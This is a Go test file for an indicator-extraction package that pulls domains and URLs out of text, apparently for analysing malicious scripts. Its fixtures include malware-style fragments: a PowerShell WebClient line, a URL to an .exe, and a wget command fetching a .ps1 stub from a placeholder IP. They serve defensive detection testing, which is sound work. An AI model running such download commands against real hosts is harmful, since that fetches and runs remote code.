package indicators

import "testing"

func domains(text string) map[string]bool {
	out := map[string]bool{}
	for _, f := range Scan(text) {
		if f.Type == "domain" {
			out[f.Value] = true
		}
	}
	return out
}

func urls(text string) []string {
	var out []string
	for _, f := range Scan(text) {
		if f.Type == "url" {
			out = append(out, f.Value)
		}
	}
	return out
}

func TestDomainNoise(t *testing.T) {
	noise := []string{
		"$p.ReferencedAssemblies.AddRange(@('System.dll','System.Net.dll'))", // .NET assembly
		"using System.IO;",                     // .NET namespace
		"$w = New-Object system.net.webclient", // dotted identifier
		"'htgcZANP+2HcirLH)q.Es`>UZ\\YNES{|}",  // junk comment line
		"#N7.KR%d+X[YT<F/@\\bL,Dn{}|",          // upper-case junk
		"x = \"Y.kz\"",                         // one-letter upper-case label
		"AAAAQUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk.coAAAAAAAAAA", // inside Base64
	}
	for _, n := range noise {
		if d := domains(n); len(d) > 0 {
			t.Errorf("%q: reported %v", n, d)
		}
	}
	keep := map[string]string{
		"download from evil.example.com now":     "evil.example.com",
		"short link https://t.co/abc":            "t.co",
		"Server: Example.com":                    "example.com",
		"URL: HTTP://UPDATE.EXAMPLE.NET/A":       "update.example.net",
		"https%3A%2F%2Fdl.example.co.za%2Fx.exe": "dl.example.co.za",
		"http://cdn.example.org/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/r/s/t/u/v/w/x/y/z/0/1/2/3/4/5/file.ps1": "cdn.example.org",
	}
	for text, want := range keep {
		if !domains(text)[want] {
			t.Errorf("%q: lost %q (got %v)", text, want, domains(text))
		}
	}
}

// PowerShell accepts typographic quotes as string delimiters.
func TestURLEndsAtTypographicQuote(t *testing.T) {
	got := urls("wget ”http://192.0.2.10/25/stub.ps1” -OutFile x")
	if len(got) != 1 || got[0] != "http://192.0.2.10/25/stub.ps1" {
		t.Fatalf("got %q", got)
	}
}
